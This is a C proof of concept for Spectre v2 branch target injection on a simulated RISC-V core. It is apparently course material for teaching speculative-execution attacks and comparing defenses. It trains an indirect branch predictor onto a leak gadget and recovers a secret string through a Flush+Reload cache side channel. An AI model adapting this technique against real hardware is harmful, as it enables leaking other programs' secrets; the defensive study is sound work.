/* spectre_v2_rv.c — Spectre v2 (branch target injection) PoC for RV64GC on gem5.
 *
 * Companion to spectre_v1_rv.c. Same course lineage (UT Austin ECE 382N-Sec,
 * https://github.com/ece382n-sec/Example-PoCs) and the same Flush+Reload cache
 * channel; only the speculation primitive differs.
 *
 *   v1 (bounds-check bypass): mistrain a CONDITIONAL branch (`idx < size`) so
 *       the chip speculatively runs a gadget past a failed bounds check.
 *   v2 (branch target injection): mistrain an INDIRECT branch (a `jalr` through
 *       a function pointer) so the chip speculatively runs a gadget that is NOT
 *       the architecturally-correct call target.
 *
 * Mechanism (Kocher et al., "Spectre Attacks: Exploiting Speculative
 * Execution", IEEE S&P 2019, §IV / the branch-target-injection variant):
 *   1. An indirect call site `dispatch()` calls through a function pointer `fp`.
 *   2. TRAIN: set fp = leak_gadget and call dispatch() repeatedly. The core's
 *      indirect-branch predictor (gem5: SimpleIndirectPredictor, keyed on the
 *      jalr PC + global history) caches leak_gadget as dispatch's target.
 *   3. ATTACK: set fp = safe_target (the benign, architecturally-correct
 *      target) but FLUSH fp from the cache so the jalr's target operand
 *      resolves late. While it resolves, the front end predicts the trained
 *      target and speculatively runs leak_gadget with an out-of-bounds index.
 *   4. leak_gadget reads a secret byte and uses it as an index into a 256-entry
 *      probe array, leaving a cache footprint. The jalr then resolves to
 *      safe_target and the speculative work is squashed -- but the probe line
 *      stays warm, so Flush+Reload recovers the secret byte.
 *
 * This is a SIMULATION-ONLY teaching artifact: it leaks a secret in its OWN
 * address space inside the gem5 RV64GC O3 model, using gem5-specific primitives
 * (cbo.flush, rdcycle). It is not an exploit against any real system.
 *
 * Training note: periodic training does NOT reliably mispredict the indirect
 * target in this model (the predictor learns the fixed schedule) -- the
 * baseline periodic build leaks 0/8. Use the randomized build (-DRAND_TRAIN,
 * registered as `spectre_v2_rand`), which leaks 8/8 on both BOOM and P870,
 * exactly as v1 needed RAND_TRAIN to defeat LTAGE.
 *
 * Variants (same source, like v1):
 *   baseline : SPEC_BARRIER() compiles to nothing  -> secret leaks (rand build)
 *   lfence   : -DUSE_LFENCE -> SPEC_BARRIER() == spec.fence before the indirect
 *              call. NOTE: measured NOT to block v2 (leaks 8/8) -- spec.fence is
 *              a v1 barrier (it stops speculation past a *conditional* branch);
 *              it does not stop branch-target injection, whose real software
 *              mitigation is retpoline / IBRS (not modeled here). It is built
 *              for parity with v1 and to document this (correct) negative result.
 *              The HARDWARE defenses SPT and DoM DO block v2 (0/8), because they
 *              gate the secret-dependent transmit load regardless of how the
 *              misspeculation was induced.
 */
#include "../riscv_asm.h"
#include "../color.h"
#include <assert.h>
#include <ctype.h>
#include <inttypes.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>

#define PAGE_SIZE 4096
#define SYMBOL_CNT 256
#define STRIDE 64        /* one cache line; keeps probe L1-resident in gem5 */
#define REP 16           /* reload rounds averaged per secret byte */
#define TRAINING_EPOCH 8 /* indirect-target training calls before each attack */
#define BUF_SIZE 20

/* Randomized training (compile with -DRAND_TRAIN): vary the number of training
 * calls and decorrelate the global history entering the dispatch jalr, so a
 * history-indexed indirect predictor cannot tag a stable context and keep
 * mispredicting to the stale target. Mirrors spectre_v1_rv.c. */
#define TRAIN_MIN 6
#define TRAIN_MAX 20

static uint64_t _rng_state = 0x9e3779b97f4a7c15ull;
static inline uint64_t rng_next(void) {
    uint64_t x = _rng_state;
    x ^= x << 13; x ^= x >> 7; x ^= x << 17;
    _rng_state = x;
    return x;
}

/* Global-history decorrelation: a random-length chain of random-outcome dummy
 * branches, so the dispatch jalr is reached with a noisy, aperiodic history. */
static volatile int _decorr_sink;
static inline void decorrelate(uint64_t k) {
    int s = 0;
    for (uint64_t i = 0; i < k; i++) {
        if (rng_next() & 1u) s += 1; else s -= 2;
    }
    _decorr_sink = s;
}

const char *secret = "ece382n!";   /* short to keep sim time down (matches v1) */

/* branchless select, so picking train-vs-attack index leaks no branch itself */
static inline size_t csel(size_t T, size_t F, bool pred) {
    size_t mask = -(size_t)(!!pred);
    return (T & mask) | (F & ~mask);
}

static uint64_t calibrate_latency(void) {
    uint64_t hit = 0, miss = 0, rep = 1000;
    uint8_t *data = malloc(64);
    assert(data);
    _maccess(data);
    for (uint64_t n = 0; n < rep; n++) {
        uint64_t s = _timer_start();
        _maccess(data);
        hit += _timer_end() - s;
    }
    hit /= rep;
    for (uint64_t n = 0; n < rep; n++) {
        _mm_clflush(data);
        _mm_mfence();
        uint64_t s = _timer_start();
        _maccess(data);
        miss += _timer_end() - s;
    }
    miss /= rep;
    uint64_t t = ((2 * miss) + hit) / 3;
    printf("Avg hit: %" PRIu64 ", miss: %" PRIu64 ", threshold: %" PRIu64 "\n",
           hit, miss, t);
    free(data);
    return t;
}

static void decode_state(char *c, uint64_t *hits) {
    uint64_t most = 0; unsigned char raw = 0;
    /* Skip 0..15: those probe slots are warmed by the decoy array values the
     * gadget touches when it runs architecturally during training. */
    for (size_t i = 16; i < SYMBOL_CNT; i++)
        if (hits[i] > most) { most = hits[i]; raw = i; }
    *c = isprint(raw) ? raw : '?';
    printf("  best='%c' (0x%02x, hits=%" PRIu64 ")\n", *c, raw, most);
}

/* ---- the probed data: known decoy bytes, with the secret just past them ----
 * array[idx] for an in-bounds idx is a small known value (a decoy probe slot);
 * for the out-of-bounds malicious index it reads the secret. Identical layout
 * to v1 so the two PoCs attack the same secret the same way. */
uint8_t array[16] = {0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15};

/* ---- the two indirect-call targets --------------------------------------- *
 * Same signature so the call site is identical whichever one fp holds. */
typedef int (*victim_fn)(uint8_t *pages, size_t idx, size_t stride);

/* Disclosure gadget: a secret-dependent load (the Spectre "transmitter"). When
 * reached speculatively with an out-of-bounds idx, array[idx] is the secret
 * byte and indexes the probe array -> cache footprint. Same body as v1's
 * gadget; here it is the mis-predicted indirect TARGET, not post-bounds-check. */
__attribute__((noinline))
int leak_gadget(uint8_t *pages, size_t idx, size_t stride) {
    return pages[array[idx] * stride];
}

/* Architecturally-correct, harmless target: never touches the probe array. */
__attribute__((noinline))
int safe_target(uint8_t *pages, size_t idx, size_t stride) {
    (void)pages; (void)idx; (void)stride;
    return 0;
}

/* The poisoned indirect branch. fp is volatile and lives in memory, so the
 * call compiles to a load of fp followed by `jalr` through it; flushing fp
 * delays the jalr's target resolution and opens the speculation window. */
static victim_fn volatile fp;

__attribute__((noinline))
int dispatch(uint8_t *pages, size_t idx, size_t stride) {
    SPEC_BARRIER();      /* DEFENSE (-DUSE_LFENCE): serialize before the indirect
                          * call so the predicted target cannot run early. */
    return fp(pages, idx, stride);   /* indirect call -> jalr  (Spectre v2) */
}

static void flush_probes(uint8_t *pages, size_t stride) {
    for (size_t j = 0; j < SYMBOL_CNT; j++)
        _mm_clflush(pages + j * stride);
}

int main(void) {
    uint64_t threshold = calibrate_latency();
    printf("-----------------------------------------\n");
#ifdef USE_LFENCE
    printf(CYAN_F "Variant: LFENCE (spec.fence defense ENABLED)\n" RESET_C);
#else
    printf(YELLOW_F "Variant: BASELINE (no defense)\n" RESET_C);
#endif
#ifdef RAND_TRAIN
    printf("Training: RANDOMIZED (run-length + history decorrelation)\n");
#else
    printf("Training: PERIODIC (fixed epoch=%d)\n", TRAINING_EPOCH);
#endif
    printf("Primitive: INDIRECT BRANCH (jalr through a poisoned function ptr)\n");

    uint8_t *pages = mmap(NULL, STRIDE * SYMBOL_CNT, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    assert(pages != MAP_FAILED);
    memset(pages, 1, STRIDE * SYMBOL_CNT);
    size_t stride = STRIDE;

    size_t malicious_index = (uintptr_t)secret - (uintptr_t)array;
    printf("secret@%p array@%p  gadget@%p safe@%p  malicious_index=%#zx\n",
           (void *)secret, (void *)array, (void *)leak_gadget,
           (void *)safe_target, malicious_index);
    printf("-----------------------------------------\n");

    char buf[BUF_SIZE] = {0};
    size_t slen = strlen(secret);
    if (slen > BUF_SIZE - 1) slen = BUF_SIZE - 1;

    /* For each secret byte: TRAIN the indirect predictor to leak_gadget with a
     * run of in-bounds calls, then make the attack call the LAST iteration so
     * its speculative footprint is the freshest state at reload. Each iteration
     * flushes the whole probe array first, so a training call's architectural
     * (decoy) footprint is cleared before the attack iteration measures. */
    for (size_t c = 0; c < slen; c++) {
        uint64_t hits[SYMBOL_CNT] = {0};
        for (size_t r = 0; r < REP; r++) {
#ifdef RAND_TRAIN
            size_t train = TRAIN_MIN + (size_t)(rng_next() % (TRAIN_MAX - TRAIN_MIN + 1));
#else
            size_t train = TRAINING_EPOCH - 1;
#endif
            for (size_t t = 0; t <= train; t++) {
                bool is_attack = (t == train);
#ifdef RAND_TRAIN
                size_t train_idx = (size_t)(rng_next() % sizeof(array));
#else
                size_t train_idx = r % sizeof(array);
#endif
                size_t index = csel(malicious_index + c, train_idx, is_attack);

                flush_probes(pages, stride);
                if (is_attack) {
                    /* flip to the benign target, but flush it so the jalr
                     * resolves late and the trained (gadget) target runs ahead */
                    fp = safe_target;
                    _mm_clflush((void *)&fp);
                } else {
                    /* warm the predictor: this call commits with target=gadget */
                    fp = leak_gadget;
                }
                _mm_mfence();
                _mm_lfence();   /* attacker-side ordering (not the defense) */
#ifdef RAND_TRAIN
                decorrelate(1u + rng_next() % 6u);
#endif
                _no_opt(dispatch(pages, index, stride));
            }
            for (size_t i = 0; i < SYMBOL_CNT; i++) {
                size_t idx = (i * 167 + 13) % SYMBOL_CNT;
                if (_time_maccess(pages + idx * stride) <= threshold)
                    hits[idx]++;
            }
        }
        printf("char %zu:\n", c);
        decode_state(&buf[c], hits);
        if (c == 0) {
            for (size_t sidx = 0; sidx < SYMBOL_CNT; sidx++)
                printf("HIST %zu %" PRIu64 "\n", sidx, hits[sidx]);
        }
    }

    printf("-----------------------------------------\n");
    printf("Expected : %.*s\n", (int)slen, secret);
    printf("Recovered: %s\n", buf);
    size_t ok = 0;
    for (size_t i = 0; i < slen; i++) ok += (buf[i] == secret[i]);
    printf("Accuracy : %zu/%zu bytes\n", ok, slen);
    munmap(pages, STRIDE * SYMBOL_CNT);
    return 0;
}
